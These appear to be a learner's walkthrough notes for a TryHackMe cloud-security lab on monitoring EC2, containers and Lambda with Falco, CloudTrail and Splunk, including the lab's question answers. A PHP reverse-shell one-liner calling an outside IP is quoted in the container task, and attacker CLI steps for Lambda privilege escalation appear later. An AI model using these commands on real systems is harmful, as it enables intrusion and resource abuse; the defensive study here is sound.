# L2 - 6.5. Monitoring AWS Workload

### Task 1 - Introduction

There are many ways to run applications and tasks in the cloud. Lab machines on EC2, containers, and serverless Lambda functions are among the most common workload types. Although they can all run the same code, each introduces its own monitoring challenges. In this room, you will explore the features of common AWS workloads, how attackers target them, and how to monitor them using Falco and CloudTrail.

### Task 2 - Monitoring EC2

**EC2 and AWS Services:**  

- AWS Systems Manager (SSM)
- AWS SSM Session Manager
- Amazon EC2 Auto Scaling

**1. AWS Systems Manager**

AWS Systems Manager (SSM) is a service for managing your EC2 instances. You can use it to install software, update the OS, manage services, or run an automation script on a group of hosts. This is a managed, agent-based service, meaning that you have to install a program on your EC2 instance to use SSM. The agent will establish a connection to AWS and wait for new tasks in real time. For example:

1. You prepare a predefined command or custom script and select the targets
2. Once you run the command, CloudTrail logs **SendCommand** management event
3. The command history and results are saved in the AWS Systems Manager console

![Screenshot of AWS Systems Manager Run Command showing shell commands (echo Hello World and sleep 100), successful command history execution, and an associated CloudTrail-style JSON event log with user, timestamp, instance ID, and AWS-RunShellScript details.](https://cdn-images.tryhackme.com/user-uploads/678ecc92c80aa206339f0f23/room-content/678ecc92c80aa206339f0f23-1767977814392.svg)

In the wrong hands, AWS Systems Manager can become a fully functional Command and Control (C2). If the compromised organization already installed SSM agents, the adversary can deploy malware on all EC2 instances right through the Systems Manager console. From CloudTrail, you will see it as **SendCommand**. To view the full command content, use the AWS console or refer to the endpoint runtime logs (e.g. auditd) and hunt for this chain of events:

**2. AWS Session Manager**

AWS Session Manager lets you access EC2 instances directly from the AWS Console. It relies on the SSM agent and doesn't require SSH or RDP ports to be opened, since it uses console authentication instead. From CloudTrail logs, every connection is logged as a **StartSession** event. From endpoint logs, **auth.log** won't record anything useful since the connection doesn't use SSH and is tunneled through the SSM agent (like a Metasploit session). To verify whether a user logged in via SSH or SSM, you can refer to the process tree and look for the SSM keyword:

![AWS Systems Manager Session Manager browser session showing a terminal connected to an EC2 instance, with commands displaying sudo permissions and a process tree (pstree) highlighting the amazon-ssm-agent, session worker, shell, and bash processes.](https://cdn-images.tryhackme.com/user-uploads/678ecc92c80aa206339f0f23/room-content/678ecc92c80aa206339f0f23-1767948480185.png)

**3. Amazon EC2 Auto Scaling**

Imagine you build a TryPaintMe SaaS application that repaints the uploaded images with AI. You host it on EC2 and start from a single EC2 instance. Once demand is high and the instance is at 100% CPU, you add more and more instance copies (workers) to process requests in parallel until CPU usage is normalized.  In other words, you scale up the workloads. Amazon EC2 Auto Scaling is a widely used service that automates this process:

![image.png](L2%20-%206%205%20Monitoring%20AWS%20Workload/image.png)

At peak time, the app may use thousands of workers. When demand is low, it may shrink down to just a dozen. The lifespan of the autoscaled instances can be as short as a few minutes, which introduces monitoring challenges. Just think how much fun it is to install SIEM and EDR agents every time scaling happens! The issues your SOC team faces may include:

- **EDR Limitations:** EDR agents often require a reboot or some time to apply their local ML. If the instance lifespan is just 10-15 minutes, EC2 becomes far less useful
- **Tricky Host Management:** With autoscaling, it becomes hard to maintain a reliable asset inventory list.You'd need a script that deploys the SIEM/EDR agent on autoscaled instances
- **Evidence Preservation** evidence is lost when an instance is terminated during a downscale event.You'd need a complex automation to preserve the evidence DFIR

Even if autoscaled instances are short-lived, they are still worth protecting. The SOC priority may be lower, but the risk is real: an attacker can exploit a vulnerable app and gain a shell on a randomly-chosen worker. If the instance terminates mid-attack, they can simply exploit the same vulnerability again, repeating until they reach their objective.  

**Answer the questions below**

> Which CloudTrail events can you use to track SSM commands and sessions?
> 

SendCommand, StartSession

SendCommand: Tracks the execution of remote commands (e.g., AWS-RunShellScript) on managed instances.
StartSession: Logs the initiation of an interactive Session Manager session to an EC2 instance.
TerminateSession: Logs the ending of an active Session Manager session.

> Which AWS service adjusts the right number of EC2 instances to match demand?
> 

Amazon EC2 Auto Scaling

### Task 3 - Falco for EC2

**Runtime Event Context**

Auditd is a powerful utility for monitoring runtime events that is heavily used in the Linux. However, its output is inconvenient to read, and its records lack important context. At some point during EC2 monitoring, Auditd will make it hard for you to prepare complex detection rules or apply correct exclusions. 

**Falco Overview**

Falco is an open-source runtime threat detection engine for Linux that relies on [prebuilt(opens in new tab)](https://github.com/falcosecurity/rules/blob/main/rules/falco_rules.yaml) or custom rules. The way you write those rules determines Falco role: you can either create low-level rules to capture raw events, as on the terminal above, or define high-level detection rules that generate SIEM-style alerts on suspicious behavior and forward them to a SIEM via syslog or HTTP. See the examples below:

![image.png](L2%20-%206%205%20Monitoring%20AWS%20Workload/image%201.png)

You can start from the Splunk query below to get a quick overview of what's happening on the system:

![Screenshot of a Splunk search results page showing a query over process execution events, with a table listing timestamps, usernames, session IDs, process IDs, command lines, parent processes, executable paths, and exit codes.](https://cdn-images.tryhackme.com/user-uploads/678ecc92c80aa206339f0f23/room-content/678ecc92c80aa206339f0f23-1768435389756.png)

```c
index=task3
| rename output_fields.* as *
| rename proc.tty as logon.session, evt.rawres as exit.code
| table _time user.name logon.session proc.pid proc.cmdline proc.ppid proc.pexepath exit.code
```

**Falco Applications**

Falco can be used for traditional Linux runtime logging, has both strengths and limitations, and is comparable to tools like Auditd or Sysmon for Linux. Its strongest use case, though, is in cloud workloads such as Amazon EC2, where it can cover containerized environments and edge cases where traditional tools fail. Let's look at a few examples:

| **The Task** | **Failure Example** | **Falco Approach** |
| --- | --- | --- |
| Monitor a thousand tiny **t3a.micro** EC2 instances | Deploy SIEM and EDR agents and overload the instances, since the agents use more than 4GB of disk space and 1GB of memory combined | Deploy Falco, collect the most important events, and enable log delivery to SIEM via syslog. The resource overhead should be minimal |
| Monitor short-lived EC2 instances within the **autoscaling** group | Install Auditd and receive terrabytes of logs in SIEM from many autoscaled and identical instances, where 99% is noise you can discard | Install Falco and move the detection rules from SIEM to the local engine. By shipping ready alerts, you drastically reduce the data sent to SIEM |
| Monitor runtime events from **containers** hosted on EC2 | You install Sysmon for Linux on the EC2 instances, but find out it doesn't have visibility into events coming from containers | Switch to Falco, which was originally designed to monitor containerized cloud environments and provides the needed container context |

**Practice:** Open Splunk, search for **All Time**, and start your search from the `index=task3` query. You will analyze the format in which Falco records raw events and high-level alerts.

**Answer the questions below**

> Investigate the low-level Falco events coming from ec2-demo. When was Morgan Blake's local password changed?
> 

2026-01-14 23:44:19

add to the query: host="ec2-demo" passwd

```jsx
index=task3 host="ec2-demo" passwd
| rename output_fields.* as *
| rename proc.tty as logon.session, evt.rawres as exit.code
| table _time [user.name](http://user.name/) logon.session proc.pid proc.cmdline proc.ppid proc.pexepath exit.code
```

![image.png](L2%20-%206%205%20Monitoring%20AWS%20Workload/image%202.png)

> What GitHub repository name did Morgan clone to the VM?
> 

react-boilerplate

add to the query: GitHub

![image.png](L2%20-%206%205%20Monitoring%20AWS%20Workload/image%203.png)

> Now switch to the high-level alerts coming from srv-prodgw. What rule has triggered the alert you see?
> 

Search Private Keys or Passwords

![image.png](L2%20-%206%205%20Monitoring%20AWS%20Workload/image%204.png)

### Task 4 - Monitoring Containers

**Intro to Containers**

Containers are the second common workload type in AWS. Think of a container as a ready-to-run environment: it bundles an app plus everything it needs (e.g., a Python web server) into a package. Instead of installing five programs on an EC2 instance, you can build five containers and use EC2 as a compute host. Containers align well with microservice applications, so they are widely used by product companies. 

**Common workload type in aws:** 

**Virtual Machines (Amazon EC2):** Provides full root/administrator control over a virtual server, allowing you to run operating systems (Linux, Windows) and manage your software stack manually.  **2. Containers (AWS ECS / Amazon EKS / AWS App Runner):** Packages code and dependencies together into lightweight, isolated execution units to run portably across host instances.**3. Serverless Compute (AWS Lambda):** Executes code directly in response to events without provisioning, managing, or scaling underlying servers at all.

![A container illustration.](https://cdn-images.tryhackme.com/user-uploads/678ecc92c80aa206339f0f23/room-content/678ecc92c80aa206339f0f23-1769557800265.png)

SOC scenario: your company is gradually migrating its product from on-premises VMs to 500 Docker containers running on 150 EC2s. You are tasked to achieve the same visibility into process, file, and network events in containers as you had in on-premises. To begin with, let's explore the two questions below:

1. What does "monitoring containers" mean for your team?
2. Which software to install to monitor containers, and how?

**Monitoring Containers**

Containers run on top of a host VM, so "monitoring containers" means monitoring both the host and every container on it. If the host VM is compromised (e.g., through exposed SSH), all containers are at risk. If a single container is compromised (e.g., via a flaw in a website it runs), the impact is limited to that container, unless the attacker finds a way to escape to the host or another container. Below are two attack scenarios involving containers:

Every component can be valuable to an attacker: the EC2 host is an attractive target for cryptomining, the website container could be abused to serve malicious ads, and the database container may contain sensitive customer data. Still, whether you are securing a host or a container, the common Initial Access methods are the same:

- **Host Risk**: Exposed remote access service, such as SSH and VNC
- **Container Risk**: Exposed container management interface ([Example(opens in new tab)](https://thehackernews.com/2025/05/new-self-spreading-malware-infects.html))
- **Common Risks**:
    - Exposed and vulnerable web or database application
    - Supply chain attack via software or its dependencies

**Tools for Container**

If you run **ps** inside a container, you will only see its own processes because it is isolated, "sandboxed" from the host and other containers. But if you run the same command from the host, you'd see all processes, both host and container ones. This is why you should install a monitoring agent directly on the EC2 instances (hosts) to have visibility over all process, file, and network events.

Note that not all security tools can differentiate host and container events. For example, Auditd and some EDRs log both host and container events in a single stream, leaving you to guess if the process was launched on the host or in some container. Container context is very important, and in the next task, we will explore Falco as a more suitable, container-aware tool.

**AWS Fargate**

[AWS Fargate(opens in new tab)](https://docs.aws.amazon.com/eks/latest/userguide/fargate.html) is a service that allows you to run "serverless" containers on AWS without hosting any underlying EC2 hosts. You must be aware that this service is getting more popular and introduces major monitoring challenges that you, a SOC L2 analyst, may need to articulate at some point. With AWS Fargate:

1. **All host-based SIEM and EDR agents will stop working**(You can't access the underlying hosts/EC2s to install the agents)
2. **You will need a tool that works with Fargate, such as Falco**(The tool must support  deployment, note it for future read)
    
    sidecar
    

**Answer the questions below**

> Does an EC2 instance have access to the events of its containers? (Yea/Nay)
> 

Yea

> Is Initial Access to containers similar to that of plain EC2? (Yea/Nay)
> 

Yea

### Task 5 - Falco for Containers

**Falco for Containers**

Falco relies on process metadata, such as namespaces and cgroups, to map the events to correct containers. Whenever an event is generated, Falco queries the container runtime (for example, via the Docker API) to enrich the event with context such as the container name, image, and other relevant details. This container-level visibility is especially important on hosts running many containers. Knowing exactly which container triggered an event unlocks major advantages, such as:

1. Quickly identify a breached container during an incident
2. Perform targeted threat hunting against a single container
3. Build per-container baselines and ML anomaly detections
4. Create container-specific detection rules or exclusions

**Falco Rules for Containers**

The comparison table:

| **Measure** | **Raw OS Events** | **SIEM-Style Alerts** |
| --- | --- | --- |
| Rule Examples | Execve (logs process creation); Openat (logs file access) | Wget From Suspicious GitHub URL; File Write to Temp Folder |
| Event Volume | High volume, one record for every process/file/network event | Low volume, generates an alert only upon detection rule match |
| Threat Visibility | Full, you see every single action happening inside the container | Flexible, you choose which detection rules to build and monitor |

**Process Tree in Containers**

In default Docker setups, each container runs under its own **containerd-shim** process, which shows a container ID in its command line. By moving up the process tree from **find** to the **containerd-shim**, you can identify the exact container where the command occurred. To get the container name and image, you will need to query the Docker API (similar to how Falco does):

Querying Container Context by ID

```bash
root@ec2-demo:~$ docker container ls --filter "id=c1ac9"
CONTAINER ID   IMAGE                     PORTS    NAMES
c1ac9c6d51d7   wordpress:php8.2-apache   80/tcp   www-tryhatme-prod
```

**Practice:** Continue with Splunk and run the `index=task5` query for **All Time**. The lab will cover a container breach through a vulnerable web app.

**Answer the questions below**

> Which two containers are visible in Falco logs?
> 

 thm-db, thm-web

run the query: index=task5 then filter: output_fields.container.name

![image.png](L2%20-%206%205%20Monitoring%20AWS%20Workload/image%205.png)

> What container image does the web container use?
> 

thm/website:latest

![image.png](L2%20-%206%205%20Monitoring%20AWS%20Workload/image%206.png)

> What is the absolute path to the Apache web server?
> 

/usr/sbin/apache2

![image.png](L2%20-%206%205%20Monitoring%20AWS%20Workload/image%207.png)

> What was the first Discovery command executed through the web?
> 

whoami

filter related parts: 

```jsx
index=task5 "output_fields.container.name"="thm-web"
| table _time output_fields.proc.pexepath  output_fields.proc.exepath output_fields.proc.ppid output_fields.proc.pid output_fields.proc.cmdline
```

![image.png](L2%20-%206%205%20Monitoring%20AWS%20Workload/image%208.png)

> What command line allowed the attacker to open a reverse shell?
> 

php -r '$sock=fsockopen("115.190.98.228",9999);exec("bash <&3 >&3 2>&3");’

![image.png](L2%20-%206%205%20Monitoring%20AWS%20Workload/image%209.png)

### Task 6 - AWS Lambda Theory

**Meet AWS Lambda**

AWS Lambda is a serverless compute service for running code without thinking about servers. It allows you to create Lambda functions, small blocks of code that run in response to events. AWS manages and scales the servers for you; you pay only for the compute time you consume. Lambda functions have many different use cases and can sometimes replace the need for EC2 or containers. Below are a few Lambda use cases:

- Resize the provided image and put it into the S3 bucket (diagram below)
- Act as a web application backend or a "glue" between its components
- Isolate, disable, or delete an AWS resource upon a  finding
    
    GuardDuty
    
- Create an EC2 lab instance after receiving a Slack or MS Teams webhook

![Diagram of an event-driven AWS workflow where a user uploads an image to an S3 bucket, triggering a Lambda function that processes the image and stores the resized output in a separate S3 bucket.](https://cdn-images.tryhackme.com/user-uploads/678ecc92c80aa206339f0f23/room-content/678ecc92c80aa206339f0f23-1768509518619.svg)

**Lambda Security Controls**

Lambda function security mainly depends on three things: the **function code** (Python, Node.js, or any other runtime); the **trust policy**, which determines who can edit or trigger the function; and the **execution role**, which defines what the function is allowed to do in AWS. Just like with EC2, if a Lambda function needs to access other AWS services, such as S3.

**Risks of AWS Lambda**

AWS Lambda is a really fun service, as you can find it in DFIR reports throughout all MITRE tactics. Remember, a Lambda function is just the code you write plus the execution role you define. Same as with EC2, if the code is vulnerable or the role is overly permissive, Lambda can become an attack vector. See the examples below:

- [Initial Access(opens in new tab)](https://unit42.paloaltonetworks.com/compromised-cloud-compute-credentials): Vulnerable Lambda functions can be abused to leak AWS credentials, such as tokens or access keys
- [Persistence(opens in new tab)](https://cloud.hacktricks.wiki/en/pentesting-cloud/aws-security/aws-persistence/aws-lambda-persistence/index.html): Adversaries can create malicious functions that will open a backdoor if specific conditions are met
- [Privesc(opens in new tab)](https://github.com/RhinoSecurityLabs/AWS-IAM-Privilege-Escalation?tab=readme-ov-file#15-passing-a-role-to-a-new-lambda-function-then-invoking-it): If you can modify the function that uses AdministratorAccess policy - it's like you are an admin, too
- [Impact(opens in new tab)](https://heimdalsecurity.com/blog/new-malware-leveraged-cryptominers-to-target-aws-lambda/): Lambda functions can be used to automate malicious actions or even run cryptomer malware

**Lambda and CloudTrail**

To begin with Lambda monitoring, filter for **readOnly=false** CloudTrail events with the event source set to **lambda.amazonaws.com**. All remaining events are worth vigilant monitoring. For example, the event below shows the img-processor function's execution role being changed to S3FullAccess. If the role name doesn't reveal its privileges, hunt back to the **CreateRole** / **PutRolePolicy** events to inspect its effective level of access.

Overall, you should focus on these Lambda events:

| **Event** | **Use Case** |
| --- | --- |
| `AddPermission*` | This event changes the function's trust policy. Be especially cautious with events where the **principal=***, as it allows a public, anonymous access to the function |
| `PublishLayerVersion*`, `UpdateFunctionCode*` | These two events can indicate a change to the function code or its dependencies. The changes can embed backdoors or make the function perform malicious actions in AWS |
| `CreateFunction*`, `UpdateFunctionConfiguration*` | In these events, look at the execution role of the function. If the role is overly permissive, such as AdministratorAccess, raise an alarm with your IT |

**Practice:** Explore Lambda events coming from the **img-processor** function. Continue to Splunk `index=task6` query and search for **All Time**.

**Answer the questions below**

> What role was assigned to the function during its creation?
> 

img-processor-role-ztpjz457

run the query: index=task6 ,filter readOnly=false eventName : 

![image.png](L2%20-%206%205%20Monitoring%20AWS%20Workload/image%2010.png)

index=task6 readOnly=false eventName=CreateFunction20150331

![image.png](L2%20-%206%205%20Monitoring%20AWS%20Workload/image%2011.png)

> What is the function's codeSha256 after the change in its code?
> 

 [JM6U2MB9wb7p738MMZzcISed6lXCRm0GNHS0eK0UpZQ=](https://10-114-169-95.reverse-proxy.cell-prod-eu-central-1c.vm.tryhackme.com/en-US/app/search/search?q=search%20index%3Dtask6%20readOnly%3Dfalse%20eventName%3DUpdateFunctionCode20150331v2&display.page.search.mode=verbose&dispatch.sample_ratio=1&workload_pool=&earliest=0&latest=&display.page.search.tab=events&display.general.type=events&display.page.search.showFields=1&display.prefs.fieldFilter=host&sid=1787560289.46#)

filter: index=task6 readOnly=false eventName=UpdateFunctionCode20150331v2

![image.png](L2%20-%206%205%20Monitoring%20AWS%20Workload/image%2012.png)

![image.png](L2%20-%206%205%20Monitoring%20AWS%20Workload/image%2013.png)

> Soon after, the role of the function has been changed. What is the name of the new execution role?
> 

[ImageProcessorRole](https://10-114-169-95.reverse-proxy.cell-prod-eu-central-1c.vm.tryhackme.com/en-US/app/search/search?q=search%20index%3Dtask6%20readOnly%3Dfalse%20eventName%3DUpdateFunction*&display.page.search.mode=verbose&dispatch.sample_ratio=1&workload_pool=&earliest=0&latest=&display.page.search.tab=events&display.general.type=events&display.page.search.showFields=1&display.prefs.fieldFilter=host&sid=1787560539.50#)

run the query: index=task6 readOnly=false eventName=UpdateFunction*

![image.png](L2%20-%206%205%20Monitoring%20AWS%20Workload/image%2014.png)

> Lastly, the function has been made publicly accessible. What CloudTrail event confirms this misconfiguration?
> 

AddPermission20150331v2 

![image.png](L2%20-%206%205%20Monitoring%20AWS%20Workload/image%2015.png)

### Task 7 - AWS Lambda Practice

**Lambda for Persistence**

Imagine an adversary who wants to leave a stealthy backdoor in the breached AWS account for future access. If the company already uses Lambdas, they can create or backdoor one of the existing functions and introduce a hidden functionality there that will open a backdoor on demand. In the simplest example, the threat actor will:

1. Create a stealthy **totally-legit-dont-touch** Lambda function (`CreateFunction*`)
2. Add **AdministratorAccess** permissions to its role (`UpdateFunctionConfiguration*`)
3. Edit its code to create a new access key upon Lambda execution (`UpdateFunctionCode*`)
4. Make the Lambda public and allow access via Function URL (`AddPermissions*`)
5. Open the Function URL in a browser any time they need a new access key

**Lambda For Privesc**

Imagine a developer who maintains a **thm-deployer** Lambda function that deploys and configures lab EC2 instances on demand. To let the function create and set up those instances, you attach the **EC2FullAccess** and **SSMFullAccess** policies to its execution role. This is how admins or attackers would see the Lambda configuration from AWS CLI:

You do not grant the developer any privileges except for **AWSLambda_FullAccess** to manage the Lambda function. The problem here is that if an attacker compromises the low-privileged developer's IAM user, they could modify the high-privileged Lambda's code to include malicious functionality. For example, spin up hundreds of EC2 instances and use SSM to install cryptominers there:

Abusing Lambda for Privesc and Impact

```jsx
attacker@kali:~$ aws lambda update-function-code \     // UpdateFunctionCode* CloudTrail event
  --function-name thm-deployer \
  --zip-file fileb://malicious-code.zip                // The code will launch EC2 instances

attacker@kali:~$ aws lambda invoke \                   // Invoke* is not logged by default (!)
  --function-name thm-deployer results.json
```

Above is a clear case of **Privilege Escalation**. The developer's IAM user could not launch instances or use SSM directly, but the attackers gained those capabilities through the Lambda function. It also highlights how Lambda can be used to cause **Impact** by deploying a whole cryptomining infrastructure in one command. Lambda functions are a great potential for attackers.

**Practice:** This task explores the scenario from the Lambda For Privesc section above. Continue to Splunk `index=task7` query and start from the **earliest** events.

**Answer the questions below**

> What user and access key interacted with the Lambda service?
> 

 [carl.brown](https://10-114-169-95.reverse-proxy.cell-prod-eu-central-1c.vm.tryhackme.com/en-US/app/search/search?q=search%20index%3Dtask7&display.page.search.mode=verbose&dispatch.sample_ratio=1&workload_pool=&earliest=0&latest=&display.page.search.tab=events&display.general.type=events&display.page.search.showFields=1&display.prefs.fieldFilter=host&sid=1787560888.53#) , [AKIAVZZK4G6EZH7GIZY3](https://10-114-169-95.reverse-proxy.cell-prod-eu-central-1c.vm.tryhackme.com/en-US/app/search/search?q=search%20index%3Dtask7&display.page.search.mode=verbose&dispatch.sample_ratio=1&workload_pool=&earliest=0&latest=&display.page.search.tab=events&display.general.type=events&display.page.search.showFields=1&display.prefs.fieldFilter=host&sid=1787560888.53#)

run the query: index=task7

![image.png](L2%20-%206%205%20Monitoring%20AWS%20Workload/image%2016.png)

then filter user_access_key

![image.png](L2%20-%206%205%20Monitoring%20AWS%20Workload/image%2017.png)

> The attacker overwrote the Lambda code with the malicious one. What is the size of the uploaded Python code?
> 

1837 

run the query:  index=task7 UpdateFunctionCode*

check in the events: [responseElements.codeSize](https://10-114-169-95.reverse-proxy.cell-prod-eu-central-1c.vm.tryhackme.com/en-US/app/search/search?q=search%20index%3Dtask7%20UpdateFunctionCode*&display.page.search.mode=verbose&dispatch.sample_ratio=1&workload_pool=&earliest=0&latest=&display.page.search.tab=events&display.general.type=events&display.page.search.showFields=1&display.prefs.fieldFilter=host&sid=1787561402.57#) (investigated earlier event)

> The malicious code started two EC2 instances. What are their instance IDs? (Ascending, via comma)
> 

i-054e705408f5fa5de, i-056219235e66e3f94

filter eventName=RunInstances

then filter: responseElements.instancesSet.items{}.instanceId

![image.png](L2%20-%206%205%20Monitoring%20AWS%20Workload/image%2018.png)

> The code was updated again to install cryptominers on EC2 via SSM. What SSM "documentName" did the attacker use to install malware?
> 

[AWS-RunShellScript](https://10-113-146-184.reverse-proxy.cell-prod-eu-central-1b.vm.tryhackme.com/en-US/app/search/search?earliest=0&latest=&q=search%20index%3Dtask7%20eventName%3DSendCommand&display.page.search.mode=smart&dispatch.sample_ratio=1&workload_pool=&sid=1787565307.12#)

run the query: index=task7 eventName=SendCommand

then filter:  requestParameters.documentName

![image.png](L2%20-%206%205%20Monitoring%20AWS%20Workload/image%2019.png)

> Which user-agent was used by Lambda to run the malicious code?
> 

 Boto3/1.40.4

![image.png](L2%20-%206%205%20Monitoring%20AWS%20Workload/image%2020.png)

### Task 8 - Conclusion

In this room, you explored how different cloud workloads create unique monitoring challenges: EC2 Systems Manager needs dedicated rules to catch malicious commands, containers require specialized runtime visibility (for example, Falco), and AWS Lambda can appear at any stage of an incident. Combined with control plane and managed service monitoring from the previous rooms, you should now be prepared to monitor any AWS environment.

**Note for Other Clouds:** Microsoft Azure, Google Cloud, and other cloud providers offer equivalent workload options, so your monitoring strategy should remain consistent across platforms. For example, tools like Falco can be deployed in any environment, while AWS Lambda maps to Google Cloud Run on GCP and Azure Functions on Microsoft Azure. By focusing on core technologies such as container security and serverless compute, you can easily switch clouds and set up monitoring from scratch.